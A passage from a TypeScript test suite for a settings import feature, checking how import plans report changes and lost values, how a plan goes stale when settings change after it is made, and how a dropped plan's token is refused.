    expect(plan.lost.sort()).toEqual([REPORT, "acme.a.b"].sort());
    expect([plan.total, plan.skipped]).toEqual([6, 1]);
    expect(readFileSync(join(dir, "settings.json"), "utf8")).toBe(before);
  });
  it("a restart-only setting imported with its current value is not in the change list", async () => {
    const s = await stores({ [LANG]: "de" });
    const same = planImport(s, file({ [LANG]: "de" }));
    if ("problem" in same) throw new Error("refused");
    expect(same.changes).toEqual([]);
    const other = planImport(s, file({ [LANG]: "en" }));
    if ("problem" in other) throw new Error("refused");
    expect(other.changes).toEqual([LANG]);
  });
  it("an identical file is 'already matches' for the plan: no changes, nothing skipped", async () => {
    const s = await stores({ [UI]: 1.25 });
    const plan = planImport(s, file({ [UI]: 1.25 }));
    if ("problem" in plan) throw new Error("refused");
    expect([plan.changes, plan.lost, plan.total, plan.skipped]).toEqual([[], [], 1, 0]);
  });
});

describe("a plan applied after settings changed", () => {
  async function session() {
    const service = new SettingsService(await SettingsStores.load(dir));
    return { service, transfer: new SettingsTransfer(service, "1.0.0") };
  }
  const planOf = (r: ReturnType<SettingsTransfer["plan"]>) => {
    if ("problem" in r) throw new Error(r.problem.key);
    return r;
  };
  it("a value set after the plan that the file would replace: nothing is written, a fresh plan comes back", async () => {
    const { service, transfer } = await session();
    const p = planOf(transfer.plan(file({ [UI]: 1.5 })));
    expect(p.lost).toEqual([]);
    await service.set("user", UI, 1.25);
    const r = await transfer.applyPlan(p.token);
    if (!("stale" in r)) throw new Error("expected stale");
    expect(r.stale.lost).toEqual([UI]);
    expect(r.stale.token).not.toBe(p.token);
    expect(onDisk()).toEqual({ [UI]: 1.25 });
    // asked again and applied with the new token
    const done = await transfer.applyPlan(r.stale.token);
    expect("applied" in done && done.applied).toEqual([UI]);
    expect(onDisk()).toEqual({ [UI]: 1.5 });
  });
  it("a value the page was already asked about does not make it stale", async () => {
    const { service, transfer } = await session();
    await service.set("user", UI, 1.25);
    const p = planOf(transfer.plan(file({ [UI]: 1.5 })));
    expect(p.lost).toEqual([UI]);
    await service.set("user", UI, 1.75);
    const r = await transfer.applyPlan(p.token);
    expect("applied" in r).toBe(true);
  });
  it("a dropped plan keeps no file: its token is refused", async () => {
    const { transfer } = await session();
    const p = planOf(transfer.plan(file({ [UI]: 1.5 })));
    transfer.dropPlan(p.token);
    await expect(transfer.applyPlan(p.token)).rejects.toThrow("token of a plan");
  });
});
